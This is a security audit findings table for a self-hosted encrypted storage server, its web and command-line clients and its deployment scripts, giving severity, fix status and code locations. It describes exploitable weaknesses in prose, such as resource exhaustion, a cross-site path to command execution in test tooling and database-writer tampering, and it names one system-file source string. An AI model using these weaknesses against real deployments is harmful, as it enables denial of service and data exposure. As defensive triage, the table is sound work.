| HTTP4-3 / OPS4-2 | Medium | Partly (e42c5585, 6cdf603a); rest: see details | Ops | Accept | The nginx template spools any anonymous body up to 1100 MB to disk before the stone refuses it at 16 MiB | accessories/podman/stone helpProxy (nginx server block) |
| HTTP4-4 / BLACKBOX4-1 | Medium | Open (parked fix) | Backend | Fix if cheap | The fair share of stream places is defeated by spreading the places over sources: one place per address keeps everybody else out | eds-core/.../stream/StreamLimit.java:253-266, 330-345 fairShare; TrustedProxies key |
| HTTP4-5 / R5-HTTP-5 | Low | Open (parked fix) | Backend | Fix if cheap | Every aborted, too slow or revoked download is logged as an ERROR with a full stack trace and a reference | eds-core/.../services/FailureMapper.java:66-69; CommonService.java:206-208 |
| HTTP4-6 / DATA4-5 / BLACKBOX4-5 | Low | Open (parked fix) | Backend | Fix if cheap | An upload whose place is revoked is answered "406 VERIFICATION_WARNING: The upload failed and was rolled back: null" | eds-core/.../managers/UploadDataManager.java:263-265, 334-341 |
| HTTP4-7 / BLACKBOX4-10 | Low | Open (parked fix) | Backend | Fix if cheap | The answers of the body reception and of failures don't match the contract (408/411 with returnCode 406, no 408/411/413/503 in openapi, raw constraint violation) | BodyReceiver.java:268-269; BodyLimit.java:165-167; FailureMapper; openapi.json |
| HTTP4-8 | Info | Accepted (small groups: TLS configuration, parked) | Ops | Accept | TLS 1.2 still offers CBC suites with SHA-1 MACs | eds-quarkus/src/main/resources/application.properties (no cipher-suites) |
| DATA4-1 | Low | Open (parked fix) | Backend | Fix if cheap | An upload which runs across the end of a Circle Secret rotation deadlocks with it, and the upload is lost | eds-core/.../managers/RotationManager.java:269-296; UploadDataManager.java:139-207 |
| DATA4-2 | Medium | Open (parked fix) | Backend | Fix if cheap | Any Member can block every passphrase login of the stone for a minute at a time (own Member row held FOR SHARE while a delete of a Circle waits) | ProcessCircleManager.java:358-367; CommonDao.java:453-465, 1060-1086 beginAttempt |
| DATA4-3 | Low | Accepted (small groups: two administrators deleting each other; nothing lost) | Backend | Accept | Two administrators who delete each other deadlock; the Stone Administrator's deletion is the one rolled back | eds-core/.../managers/ProcessMemberManager.java:907-932 processDeleteAsAdmin |
| DATA4-4 | Medium | Fixed (96ff101f, 540b6fd9) | Backend | - | A WRITE Member can move a Data Object under any non-folder (another's object or thumbnail, an entry): objects hidden, target undeletable, "try again shortly" for ever | eds-core/.../managers/ProcessDataManager.java:554-568 checkFolder |
| DATA4-6 | Info | Open (parked fix) | Backend | Fix if cheap | ClaimWatch never forgets a refused claim; after 1000 distinct ones a new hold of a claim is not watched | eds-core/.../peers/ClaimWatch.java:96-110 refused |
| RUNE4-1 | Medium | Accepted (small groups: hostile Member needed) | Rune | Accept | Repeating calendar events written by one Member freeze every Member's Rune for tens of seconds after each login, every 30 minutes and after each change | webui/src/features/calendar.ts:116-133, 580-621; reminders.ts:56-124 |
| RUNE4-4 | Info | Open (parked fix) | Rune | Fix if cheap | Forgot your passphrase: when the login after a successful recovery fails, Rune shows a raw error and a second press says the code is wrong | webui/src/account.ts:196-215; components/account-recovery-dialog.ts:47-65 |
| RUNE4-5 | Info | Open (parked fix) | Rune | Fix if cheap | Rune's mirror of the name rule mangles names the stone takes (emoji sequences) and depends on the browser's Unicode version | webui/src/e2e/name-rules.ts:27-45; components/plans-pane.ts:73 |
| RUNE4-6 | Info | Open (parked fix) | Rune | Fix if cheap | Plans written by Tolk which Rune's new form checks show as damaged | webui/src/features/shapes.ts:37-48; eds-cli/internal/commands/plan.go:112-128, 412-415 |
| RUNE4-7 | Low | Accepted (small groups: hostile Member needed) | Rune | Accept | The location pane reads every track entry of the last day, and a READ Member can add them without limit | webui/src/components/location-pane.ts:72-73; features/declarations/location.json |
| RUNE4-8 | Info | Open (parked fix) | Rune | Fix if cheap | The invitation dialog says the link expires after 7 days, whatever the stone's setting | webui/src/components/invite-dialog.ts:79 |
| OPS4-1 | Medium | Fixed (534ff66c, 53e543f0) | Ops | - | stone/eds.sh masterkey load\|rotate send the MasterKey secret, the Stone Administrator's passphrase and the claim code through the environment's HTTP proxy | accessories/podman/stone:1696, 1735; eds.sh:372, 1257, 1292; RUNNING.md curl examples |
| OPS4-3 | Medium | Partly (fa5e8549, aa4c4c1d); rest: TOPIC6-6 | Ops | Accept | stone help masterkey tells every stone to run masterkey generate --next; each gets a different next MasterKey and all but one lock at the take-over | accessories/podman/stone:601-611 helpMasterKey; MasterKey.java:832 "loads it: try again" |
| OPS4-4 | Low | Accepted (small groups: operations, parked) | Ops | Accept | stone check reports [OK] for trusted-proxy lists which trust everybody or every process of the host (0.0.0.0/0, ::/0, ::ffff:127.0.0.1, own address) | accessories/podman/stone:1179-1204 trustsThisHost; SourceFilter start warning |
| OPS4-5 | Low | Accepted (small groups: developer tooling only) | Ops | Accept | FitNesse's saveAccount responder writes a password file into eds-testing/ without the login; the lock-down list and eds.sh's check don't cover it | eds-testing/plugins.properties:9; eds.sh:1092 |
| OPS4-7 | Info | Accepted (small groups: operations, parked) | Ops | Accept | The scripts strip every blank from an operator-chosen claim code; the stone trims only, so a code with an inner space can't be claimed with masterkey load | accessories/podman/stone:1685; eds.sh:1247; ClaimCode.java:253 |
| OPS4-8 | Info | Open (parked fix) | Docs | Fix if cheap | RUNNING.md's Encrypting in the Client walk-through fails: the stone refuses a PEM public key | RUNNING.md:1551-1600; ProcessMemberRequest.java:457 |
| OPS4-9 / R5-BBOX-12 | Info | Open (parked fix) | Docs | Fix if cheap | Docs not following the round-3 changes: Rune's account recovery "still to come", the claim banner "kept in memory only" | RUNNING.md:446-450, 767; ClaimCode.java:197 |
| OPS4-10 | Info | Accepted (small groups: build tooling, parked) | Ops | Accept | The image build can't work offline: --no-cache and apk upgrade --no-cache need the Alpine mirrors, and nothing says so | eds.sh:311; accessories/podman/Containerfile:35 |
| OPS4-11 | Info | Accepted (small groups: build tooling only) | Ops | Accept | The CVE suppressions of .grype.yaml no longer match anything, so they can't be told from live ones | .grype.yaml |
| F4-2 | Medium | Accepted (small groups: developer tooling only). parked fix 5c81a19e | Ops | Accept | FitNesse started by eds.sh: while the developer's browser holds the login, any web page can save a page with a COMMAND_PATTERN and run it, so a page visited in that browser runs commands as the developer | eds.sh:1116 (`-a` Basic login); eds-testing/plugins.properties (`saveData`, `test` on); RUNNING.md:1648 |
| F4-3 | Low | Accepted (small groups: hostile Member needed). parked fix 6b0dc415 | Rune | Accept | Rune and Tolk read the same entry differently: a position's `at` (Rune `Date.parse`, Tolk RFC 3339), and numbers beyond float64 and deep nesting (Tolk fails, Rune reads) | webui/src/features/location.ts:28; eds-cli/internal/features/location.go:38 |
| F4-4 | Low | Accepted (small groups: hostile Member needed). parked fix 1eb1433e | Rune | Accept | The same RRULE repeats differently in Rune and Tolk: INTERVAL, COUNT and UNTIL are read by different rules (`INTERVAL=2.9`, `COUNT=1e3`, `UNTIL=20261231X`) | webui/src/features/calendar.ts:242-250; eds-cli/internal/features/calendar.go:333-339 |
| BLACKBOX4-3 | Low | Accepted (small groups: only the operator with the claim code names the source) | Backend | Accept | The claim accepts file:///proc/self/environ as the MasterKey source: the key is the stone's environment | eds-core/.../jce/MasterKeyFileMode.java:61-113; MasterKeyManager claim path |
| BLACKBOX4-4 / R5-DATA-1 | Low | Fixed (5061745d) | Backend | - | A concurrency failure without an SQL state becomes a 500 (NullPointerException in CommonDao.refusal) instead of the busy answer | eds-core/.../model/CommonDao.java:167, 216-226 |
| BLACKBOX4-6 | Low | Open (parked fix) | Backend | Fix if cheap | Circle, entry, data and status-key names take other spaces and double spaces inside: unique Circle names have look-alikes | eds-api/.../common/NameRule.java:56, 79, 200 |
| BLACKBOX4-7 | Low | Open (parked fix) | Backend | Owner decision | The name admin, kept for the Stone Administrator, is taken by look-alikes (Cyrillic, fullwidth), also through an invitation | ProcessMemberManager reserved-name check (create, invite, rename) |
| BLACKBOX4-9 | Low | Accepted (small groups: sustained outside attacker, temporary; no header deadline in Vert.x) | Backend | Accept | Request headers have no deadline: a trickled header keeps a connection for ever | HTTP layer settings (EDS_HTTP_IDLE_TIMEOUT); eds-quarkus/.../BodyReceiver.java |
| BLACKBOX4-12 | Info | Partly (9d6f051d); rest: see details | Backend | Fix if cheap | Misleading MasterKey replacement log lines and ERROR lines for client hang-ups | MasterKeyManager start messages; CommonService "A request which no endpoint answered failed" |
| TOPIC1-1 | Low | Partly (540b6fd9); rest: see details | Backend | Fix if cheap | The contract of updateData doesn't say that a target which isn't a folder (or is a feature folder) is refused | eds-core/.../openapi/operations/data.md:23-37; eds-api/.../requests/ProcessDataRequest.java:123 |
| TOPIC1-2 | Info | Partly (540b6fd9); rest: see details | Backend | Fix if cheap | A missing target answers differently on update than on add, copy and move, and differently from a non-folder target | eds-core/.../managers/ProcessDataManager.java:555-562 (checkFolder) vs :437-441 (findParent) |
| TOPIC1-3 | Info | Fixed (540b6fd9) | Tolk | - | Tolk's fake stone still accepts a non-folder target on PUT data/* | eds-cli/internal/fakestone/fakestone.go:563-580 |
| TOPIC1-4 / R6-DATA-5 | Info | Accepted | Backend | Accept | The other parts of DATA4-4's suggested fix are not in this change (existing bad rows, 23503 answered as retry) | eds-core/.../services/ConflictFailures.java:44; no sanity check for rows under a non-folder |
| T2-1 | Low | Open | Tolk | Owner decision | Tolk sends the passphrase in clear through the proxy of the environment to a plain-http stone that is not on loopback | eds-cli/internal/client/client.go:66-69; eds-cli/internal/ws/ws.go:202-250 |
| T2-2 | Low | Partly (53e543f0); rest: see details | Ops | Accept | ScriptsProxyTest checks four fixed files and narrow URL forms, and does not check the value of --noproxy | eds-core/src/test/.../ScriptsProxyTest.java:44-64 |
| T2-3 | Info | Fixed (53e543f0) | Docs | - | The new RUNNING.md paragraph says more than is true, and gives the wrong reason for -q | RUNNING.md:1349-1352 |
| T3-1 | Low | Accepted | Backend | Accept | A Session whose lookup checksum was made with the old MasterKey but whose crypto was sealed with the new one is not ended | eds-core/.../model/CommonDao.java:1028 (removeSessionsNotSealedWith); managers/ProcessMemberManager.java:488,496 |
| T3-2 | Info | Fixed (bad81ed0) | Backend | - | The new test uses an interleaving that can't happen in production and leaves out the one that does | eds-core/src/test/.../MasterKeyRotationTest.java:519-540 |
| T3-3 | Info | Fixed (bad81ed0) | Docs | - | The changed documents describe when the Session ends inaccurately | RUNNING.md:294-295; accessories/design/SECURITY.md, "Sessions, copies, folders, visibility and settings"; PLAN.md (the text on when the Session ends) |
| T5-1 | Medium | Partly (6cdf603a); rest: HTTP4-2 | Backend | Fix if cheap | The upload location matches any method and encoded/dot-segment paths: anonymous slow bodies bypass nginx's buffering and fill the stone's per-source body slots | accessories/podman/stone:681-736 (Caddy @upload, nginx content location); RUNNING.md:1039-1048 |
| T5-2 | Low | Fixed (6cdf603a) | Ops | - | The proxies' 17 MiB is fixed, the stone's limit is not: raising eds.data.max.inline.size breaks requests at the proxy, and the texts say the stone refuses at 16 MiB | accessories/podman/stone:666-722; RUNNING.md:1015-1050; eds-core/.../services/BodyCounter.java:97-102 |
| T5-3 | Info | Fixed (6cdf603a) | Ops | - | The stone takes PUT .../content/ (trailing slash) as the upload, the proxies don't | eds-quarkus/.../BodyLimit.java (UPLOAD content/?) vs accessories/podman/stone:681,729; RUNNING.md:1039 |
| T5-4 | Info | Fixed (6cdf603a) | Ops | - | Caddy's MB is decimal: 17MB is 16.2 MiB, 1100MB is 1049 MiB; the texts say 17 MiB | accessories/podman/stone:687,695; RUNNING.md:1042,1050 |
| T5-5 | Info | Fixed (6cdf603a) | Ops | - | ProxyTemplatesTest checks the script only, not RUNNING.md, and not methods | eds-core/src/test/.../ProxyTemplatesTest.java |
| TOPIC6-1 | Medium | Fixed (aa4c4c1d) | Ops | - | masterkey rotate on a stone without the file still says 'make it with generate --next', which is the old failure | accessories/podman/stone:1756-1758 (rotateMasterKey); eds.sh:1279-1281 |
| TOPIC6-2 | Low | Fixed (aa4c4c1d) | Ops | - | The texts do not say how the file travels between hosts, or that copies made on the way must be destroyed | accessories/podman/stone:602-606,1656-1659; RUNNING.md:272-274 |
| TOPIC6-3 | Low | Partly (aa4c4c1d); rest: NEW-10 | Ops | Accept | 'readable only by its user' does not give the mode or the owner the container needs | accessories/podman/stone:604,1339-1340; RUNNING.md:272-274; MasterKeyManager.java:269-281 |
| TOPIC6-4 | Low | Fixed (aa4c4c1d) | Ops | - | generate --next on an existing file allows --force 'if no stone was started with it', which is wrong once the file has been copied | accessories/podman/stone:1640; eds.sh:1176 |
| TOPIC6-5 | Low | Fixed (aa4c4c1d) | Ops | - | The other texts on the replacement do not say 'the same' source; the multi-stone section names only the current secret | RUNNING.md:97,975-981,1172-1181; accessories/podman/stone:279-281,487-488; eds.sh:122-124,1184-1186 |
| TOPIC6-6 / R6-CRYPTO-6 | Info | Accepted (small groups: several stones on one database, operations, parked) | Ops | Accept | Nothing tells the operator early that a stone has a different next source | accessories/podman/stone:1175-1181 (stone check); MasterKeyManager.java:365-370 (refreshVersions); StatusManager.java:286-287 |
| TOPIC6-7 | Low | Fixed (aa4c4c1d) | Ops | - | The test catches the old text, but one assertion depends on line wrapping, and the remaining wrong message is not covered | eds-core/src/test/.../MasterKeyReplacementTextsTest.java:42-53 |
| TOPIC6-8 | Info | Fixed (aa4c4c1d) | Ops | - | Help layout: the path line is out of alignment, and lines run past 80 columns with -i | accessories/podman/stone:608-609 |
| NEW-1 | Medium | Fixed (43783696, bad81ed0) | Backend | - | MasterKeyRotationIT: a Session which a login sealed with the old MasterKey behind the take-over outlived the retirement | eds-core/.../managers/MasterKeyRotationManager.java:404-420 (retire); model/CommonDao.java:1028 |
| NEW-2 | Low | Open | Backend | Fix if cheap | Upper-case external ids pass the request pattern, but lookups are case-sensitive: an existing folder is 'not found' | eds-api/.../common/Constants.java:73 (ID_PATTERN_REGEX allows A-F) |
| NEW-3 | Low | Open | Tolk | Fix if cheap | tolk mv with a new name sends a move and then a separate rename: not atomic | eds-cli/internal/commands/files.go:375-398 |
| NEW-5 | Low | Accepted (small groups: operations, parked) | Ops | Accept | The stone script's apiUrl with an IPv6 bind address builds an invalid URL (no brackets) | accessories/podman/stone:150-164 (bindAddress, localAddress, apiUrl) |
| NEW-6 / R5-CRYPTO-7 / R6-CRYPTO-3 | Low | Accepted (small groups: several stones on one database during a MasterKey replacement; nothing lost) | Backend | Accept | An invitation issued behind the flip on a stone that has not switched keeps an old-version HMAC salt: the invitee can't join and the name is blocked for 7 days | eds-core/.../managers/ProcessMemberManager.java:329; MasterKeyRotationManager.java:404-420 (retire) |
| NEW-7 | Low | Open | Backend | Fix if cheap | Values sealed by request paths behind the flip are covered only up to the retire commit: one which commits >90 s after the flip stays unreadable | MasterKeyRotationManager.java:404-420 (retire); members salt/private_key/recovery_key, trustee/invitation circle_key, row seals |
| NEW-10 | Low | Accepted (small groups: operations, parked) | Ops | Accept | stone check does not test the owner of masterkey.next: a copy owned by another user is unreadable in the container and the stone runs without a next source | accessories/podman/stone:1188-1193 (check); eds-core/.../managers/MasterKeyManager.java:269-281 |
| TOPIC8-1 | Medium | Open | Backend | Owner decision | eds_metadata.circle_id and parent_id (and type) are not sealed: a database writer who is a Trustee of a Circle which a victim Member also belongs to moves a Data Object of the victim's private Circle into the shared Circle and reads what the victim then writes into it (a content replacement) | eds-core/.../model/entities/MetadataEntity.java (no seal); ProcessDataManager.java, UploadDataManager.java |
| TOPIC9-1 | Low | Accepted (small groups: rolled back, nothing damaged, needs a Member deletion and a Circle deletion at the same moment) | Backend | Accept | A Member deletion running at the same moment as a Circle deletion can answer DATABASE_ERROR instead of passing over the Circle (the Circle is gone between the trustee query and its eager load) | CommonDao.findList; ProcessMemberManager (delete of a Member) |
| TOPIC10-1 / TOPIC10-2 | Medium | Open | Backend | Fix if cheap | A rotation end during a long write (PostgreSQL): every other write into the Circle and every request which locks it wait until that write finishes (up to the transaction timeout, after the 5 s grace), and the long write (upload, copy, move) is then the deadlock victim, answered busy and resent; nothing is lost | RotationManager.java end; UploadDataManager.java; ContentCopier; PLAN.md 'A known limit: a long write when the rotation ends' |
| TOPIC10-3 | Low | Fixed (643dc93e) | Backend | - | An upload or copy which loses a deadlock or hits a database conflict was answered 406 with the raw PostgreSQL message | UploadDataManager.rolledBack; ContentCopier.copyFailed |
| TOPIC10-7 | Info | Open | Backend | Fix if cheap | SanityManager puts e.getMessage() into an INTEGRITY_ERROR answer (check for database text, as in TOPIC10-3) | SanityManager.java:183, 215 |
| R5-AUTHZ-4 / R6-AUTHZ-3 | Low | Open | Backend | Fix if cheap | A pending invitation into a Circle is deleted silently when the Circle Secret rotates; the invitee's acceptance succeeds without the Circle | RotationManager (start: "N pending invitations were deleted"); ProcessMemberManager.processInvitation |
| R5-AUTHZ-6 | Low | Open | Backend | Fix if cheap | An administrator who alters a pending invitation to ADMIN gives the holder of the token administration | ProcessMemberManager.alterMember (~:560, no check for a pending invitation) |
| R5-AUTHZ-7 | Low | Open | Backend | Fix if cheap | Every user-triggered rotation of a Circle Secret runs twice | RotationManager.end (~:300, `again` compares the truncated start); ProcessCircleManager.rotateCircle :324 |
| R5-CRYPTO-1 | Medium | Open | Backend | Owner decision | Row seals have no freshness: an old sealed row put back with SQL is accepted (a removed or demoted Member regains access, also to data written after the removal) | jce/RowSeal.java:58-260; RowSealListener.java:62-72; RUNNING.md "Sealed rows and repairs" |
| R5-CRYPTO-2 | Medium | Open | Backend | Fix if cheap | Changing `eds.crypto.hash.algorithm` makes every stored checksum fail: content reads answer INTEGRITY_ERROR and the sanity state is saved as FAILED | Crypto.java:222-231; FetchDataManager.java:216-249; SettingManager.java:243-245, 485 |
| R5-CRYPTO-3 / R6-CRYPTO-4 | Low | Open | Backend | Fix if cheap | A Member's `pbe_iterations` (and `pbe_algorithm`) are unsealed and unbounded when read: one SQL update slows every login of the stone | MemberEntity.java sealFields (~363-377); AbstractManager.generateMemberKey (~1233-1246); member.findOfHighestPasswordCost |
| R5-CRYPTO-4 | Low | Open | Backend | Owner decision | The floor for `eds.crypto.pbe.iterations` is 1000: the operator can make every newly set passphrase nearly free to guess offline | managers/SettingManager.java:78 MIN_PBE_ITERATIONS; Settings.getPasswordIterations |
| R5-CRYPTO-6 | Low | Open | Backend | Accept | A sealed value or seal of a MasterKey version which the database names but the stone lacks locks the whole stone, and a database writer can trigger it | jce/MasterKey.java:805-838 (lacksNewer, unavailable); RowSeal.java:247-260; MasterKeyManager.refreshVersions |
| R5-CRYPTO-9 | Info | Open | Backend | Fix if cheap | The row seal's version field accepts leading zeros and five digits though versions are two bytes | RowSeal.java:268-286 (MAX_VERSION_DIGITS = 5) |
| R5-HTTP-2 | Low | Open | Backend | Fix if cheap | Chat messages the feature allows (70000 bytes) cannot be sent over the WebSocket: the connection is closed with 1009 above about 64 KiB | socket/SocketEndpoint.java:36 (MAX_FRAME_BYTES); webui features/declarations/chat.json |
| R5-HTTP-3 / R5-BBOX-1 | Low | Open | Backend | Fix if cheap | A NUL character in the account name of a login, or in any id or name field which is not run through the name rule, is answered 594 or 500 on PostgreSQL | login path (Authentication.accountName, AbstractManager lookup); data/*, dataTypes/*, status/keys/*, POST /settings lookups |
| R5-HTTP-4 | Low | Open | Backend | Fix if cheap | No graceful stop: every request in flight is cut when the stone is told to stop | application.properties (no quarkus.shutdown.timeout); ShutdownEvent observers |
| R5-HTTP-6 | Low | Open | Backend | Fix if cheap | The CORS preflight and `Access-Control-Allow-Headers` omit `If-Match`, which the upload endpoint declares | services/OriginFilter.java:73 (VALUE_HEADERS) |
| R5-HTTP-7 / R5-FEAT-7 / R6-HTTP-13 | Low | Open | Backend | Fix if cheap | Answers of the HTTP and REST layer which carry no EDS body or the wrong shape: 400, 404, 405, 414, 415 and 431 with an empty body, a malformed numeric query parameter answers a bare 404, and the HTML 404 of `/api/v1/%2e%2e/x` has no API headers | BodyLimit.refuse; BodyReceiver; FailureMapper; CircleFeatureService.getEntries/getEntryCount; StatusService.getStatus |
| R5-HTTP-8 | Low | Open | Backend | Fix if cheap | `If-Match` is not read as a list and there is no 304 for `If-None-Match` | UploadDataManager.checkIfMatch; DataService.content |
| R5-HTTP-9 | Low | Open | Backend | Owner decision | The default minimum pace of 32 KiB/s ends downloads and uploads of clients on slow links, and the message does not say which setting to change | Settings eds.stream.min.bytes.per.second (32768), eds.stream.write.timeout.seconds (60); RateFloor; BodyReceiver (10 s grace) |
| R5-HTTP-11 / R6-HTTP-6 | Low | Open | Backend | Accept | The WebSocket accepts any `Origin`, has no limit of connections per Member after AUTH, and its read frames (GET, LIST, COUNT, JOIN) are not budgeted | SocketEndpoint (no origin check); SocketHub.spend; SocketWorkProducer |
| R5-DATA-2 | Low | Open | Backend | Fix if cheap | `updateCircle`, `rotateCircle` and the other callers of `lockCircle` answer 500 for a Circle which is deleted while they wait | CommonDao.java:383-386 (lockCircle); ProcessCircleManager.java:248, 275, 322 |
| R5-DATA-3 / R5-DATA-4 / R6-HTTP-2 / R6-HTTP-4 / R6-DATA-6 | Medium | Open | Backend | Fix if cheap | A slow upload to an object, and any number of requests which wait for its rows, can hold every database connection (logins and status answer 594/500 while it runs, up to an hour); large copies take two connections and no stream place | DataDao.java:157-180 (lockContentWithThumbnails, no lock timeout); UploadDataManager.java:134-140; ProcessDataManager.java:314-376; ContentCopier |
| R5-DATA-5 | Low | Open | Backend | Fix if cheap | `updateData` writes content to a folder or to the root folder of a Circle; the content endpoints refuse it ("Folders have no content") | ProcessDataManager.java:143-196 (processUpdateData) |
| R5-DATA-6 | Low | Open | Backend | Fix if cheap | A copy and a delete of the Circle can deadlock: the copy creates its target row before it takes the source content row, against the order the delete (and the comments) rely on | ProcessDataManager.java:314-331 (createMetadata :324, lockData :331); CommonDao.java:528-545 lockRowsOfCircle |
| R5-DATA-7 / R6-DATA-1 | Low | Open | Backend | Fix if cheap | The sanity check reads a checksum and then the parts in separate READ COMMITTED statements: a write which commits in between marks sound content FAILED for good | SanityManager.java:140-160 (processEntity); SanitizerBean.java:96-108 |
| R5-DATA-8 | Info | Open | Docs | Fix if cheap | A restore after a MasterKey replacement needs the old secret, which the guide does not tell to keep | RUNNING.md:1319, 1324-1352 (Backup, Restore) |
| R5-FEAT-1 / R6-CRYPTO-1 / R6-DATA-2 | Medium | Open | Backend | Fix if cheap | The hourly and start-up sweep of expired Sessions and Invitations is wrong in any JVM time zone east of UTC (the shipped container is Europe/Berlin) | SessionEntity.java:52 (session.removeExpired); MemberEntity.java:66 (member.removeExpiredInvitations); SanityManager.clearExpired |
| R5-FEAT-2 / R6-FEAT-9 | Medium | Open | Backend | Fix if cheap | A feature in a Circle with a few thousand entries cannot be removed, and a rule change on a large history blocks the feature and the Circle | FeatureManager.removeCircleFeature (345-372); prune (898-910); remove (882-895) |
| R5-FEAT-3 / R6-AUTHZ-12 / R6-DATA-3 / R6-FEAT-1 | Low | Open | Backend | Fix if cheap | Reading a feature with expired entries deletes them without the Circle lock: concurrent readers get 503, and `count` and `entry` still count expired entries | FeatureManager.entries (613-641, prune at 624-630); count (654); entry (591) |
| R5-FEAT-4 / R6-FEAT-2 | Medium | Open | Backend | Owner decision | A removed or deleted Member's entries stay for good, among them the last position and tracks, and nobody can remove them | webui features/declarations/location.json, chat.json; FeatureManager.allowed (789-802) |
| R5-FEAT-5 / R6-FEAT-4 | Low | Open | Backend | Fix if cheap | Declaration checks are too loose: a huge `age` makes every add and listing answer 500, kinds which can never get a first entry, deep nesting answers 500, a dropped kind strands its entries | FeatureDeclaration.keep (343-374), checkAbout (293-302), readObject (257-270); FeatureManager.prune (901) |
| R5-FEAT-6 / R6-FEAT-6 | Low | Open | Backend | Accept | Signal frames have no frame-rate limit: an empty signal is free, and each signal is authenticated against the database before the interval is looked at | SocketHub.signal (~1087-1105) and Budget; FeatureManager.signal |
| R5-FEAT-8 | Info | Open | Backend | Fix if cheap | Data Type values are not checked as media types | ProcessDataTypeManager.doProcess; ProcessDataTypeRequest |
| R5-BBOX-8 | Info | Open | Backend | Fix if cheap | Entry name: a NUL at either end is dropped silently instead of refused | FeatureManager.java:825-830 (name.trim() before NameRule.flaw) |
| R5-BBOX-10 | Info | Open | Backend | Fix if cheap | The log lines of a lost name race carry names and the full SQL | Hibernate logger org.hibernate.orm.jdbc.error at WARN (application.properties) |
| R5-BBOX-11 | Low | Open | Docs | Fix if cheap | PostgreSQL connection security is not covered by the documentation or the example URLs | RUNNING.md:70 (EDS_DB_URL); accessories/podman/stone (host.containers.internal) |
| R5-BBOX-13 | Info | Open | Ops | Accept | The scripts eds.sh and `stone` build JSON by string concatenation: an account name with a quote or backslash breaks the request | eds.sh ~:1260; accessories/podman/stone (masterkey load) |
| DOC5-1 | Info | Open | Backend | Fix if cheap | The comments of eds-schema.sql disagree with the schema: "No BOOLEAN" while eds_members has two BOOLEAN columns, outdated comments above eds_members, and ticket ids | eds-core/src/main/resources/META-INF/eds-schema.sql:39, 149-152, 157-163, 225-227 |
| DOC5-2 / R5-AUTHZ-9 | Info | Open | Backend | Fix if cheap | Class and method comments which say more or less than the code: "The MasterKey is never changed", PostgreSQL's 1 GB field limit, and the three comments about who may delete or create | MasterKeyManager.java:55-60; StandardSetting.java:93-95; ProcessCircleManager.java:100, 342; AbstractManager.verifyAccount |
| DOC5-3 | Info | Open | Backend | Fix if cheap | Two texts shown to people say the wrong thing: the entropy refusal asks for "at least 20 random characters", and the refusal of a setting value names the enum, not the key | AbstractManager.java:783-790; SettingManager.java:429 |
| DOC5-4 / R6-AUTHZ-14 / R6-BBOX-7 | Info | Open | Docs | Fix if cheap | Texts of the contract (and so openapi.json) which say something the code does not: the Stone Administrator only, AUTH within 10 seconds, a temporary file for PUT, the token holds the Session, a locked setting, the database alone is not readable | OperationDocumenter.java:235; AbstractManager.java:1429; overview.md:123, 3-4; operations/data.md:142; DataService.java:408; operations/settings.md:3 |
| DOC5-5 | Info | Open | Backend | Fix if cheap | `Constants.EDS_VERSION` is hard-coded "2.0-SNAPSHOT" while the contract's `info.version` follows the project version: a release must change both | eds-api/.../common/Constants.java:34 (also :67 SERIAL_VERSION_UID); StatusBean.java:213; ManagementBean.java:195 |
| DOC5-6 | Info | Open | Backend | Fix if cheap | A name or label which exists already is answered IDENTIFICATION_WARNING (404): status keys, entries, Circles and Data Objects, while an account name gets CONSTRAINT_ERROR | StatusManager.java:177; FeatureManager.java:843; ProcessCircleManager.java:302; ProcessDataManager.java:522 |
| R6-AUTHZ-6 | Info | Open | Backend | Fix if cheap | Accepting an invitation does not check that the stone is ready | ProcessMemberManager.perform (INVITATION branch) -> processInvitation (~:1064, no call of throwIfSystemIsNotReady; processRecovery :1037 calls it first) |
| R6-AUTHZ-7 | Low | Open | Backend | Fix if cheap | A rename which only changes the case of the own account name is refused as "already exists" | ProcessMemberManager.updateOwnAccountName :711-713 (`findMemberByName` finds the own row by `name_lower`, `existing != null` without an id compare); compare ProcessCircleManager.checkAndUpdateCircleName |
| R6-AUTHZ-11 | Low | Open (regression of f9ed7aa8) | Backend | Fix if cheap | A setting is applied in memory before its transaction is known to commit: a failure after it leaves this stone with a value the database does not have | SettingManager.persistAndUpdateSetting :454-460 and deleteSetting :449-452 (`settings.set` / `settings.remove` at once); ManagementBean :232 (`SettingsSharing.changed` only on success); SettingManager.perform |
| R6-AUTHZ-13 | Info | Open | Backend | Fix if cheap | An expired invitation which is not yet swept blocks createMember and a rename to its name with "already exists" | ProcessMemberManager.createMember :208 and updateOwnAccountName :711 (`findMemberByName != null`, no exception for an expired invitation) against inviteMember :271-272 (has it); the sweep is SanityManager.clearExpired, hourly (and wrong east of UTC, R5-FEAT-1) |
| R6-CRYPTO-2 | Low | Open (regression of 17d1e24e, 6a6373b8) | Backend | Fix if cheap | The MasterKey is installed in memory before the transaction which stores its row has committed (first setup): a lost commit leaves a salt no row names, and a restart makes a new one | jce/MasterKey.unlockIf :421 (installs when the check returns); MasterKeyManager.processLocked :672-677 and setupMasterKey :824-828 (`install` inside `loadAtStartup`); ManagementBean.loadMasterKey :250-277 (on an EDSException after the install it only marks rollback and still returns `unlocked`) |
| R6-CRYPTO-5 | Info | Open (regression of b6fbd159, f9ed7aa8) | Docs | Fix if cheap | A leaked MasterKey followed by a replacement keeps every row which was forged while the old key was valid: no audit step is written down | SECURITY.md :385-395 ("What it gives", "Tampering": recovery "from then on", forgeries during the job); RUNNING.md "Replacing the MasterKey"; MasterKeyRotationManager.seal :408-428 |
| R6-CRYPTO-9 | Info | Open | Docs | Fix if cheap | The owner tag of an entry shows to a database reader which entries have the same author | EntrySeals.ownerTag :63-67 (deterministic HKDF output per Circle Secret and Member, stored plain in `eds_entries.owner_tag`); EntryEntity.sealFields :189 (sealed against change only); FEATURES.md "What the stone notes" against SECURITY.md :56, :501 (see R6-FEAT-8) |
| R6-CRYPTO-10 | Info | Open (regression of 17d1e24e, 6a6373b8) | Backend | Fix if cheap | `unlockIf` and `refreshVersions` can replace each other's `Installed` (the last writer wins) | jce/MasterKey.unlockIf :405-424 (`installed.set(tried)`) against addVersion / switchTo / refreshVersions (ManagementBean :314, MasterKeyManager :376, `updateAndGet`) |
| R6-CRYPTO-12 | Info | Open | Backend | Fix if cheap | `Circle.toString()` prints the external Circle key | eds-api/.../dtos/Circle.java :240-248 (prints `circleKey`; `Trustee.toString` omits its keys deliberately) |
| R6-HTTP-5 | Low | Open (regression of 95e790fe) | Backend | Fix if cheap | A stream place is taken before the response is written and given back only by the writer, with a lease of an hour: a cancelled request may keep it | DataService.java :282-293 (`reserveStream` in `content`), :332-340 (`streamOf`, the only `place.release()`); StreamLimit.take :219-254 (lease = `eds.stream.transaction.timeout.seconds`, default 3600) |
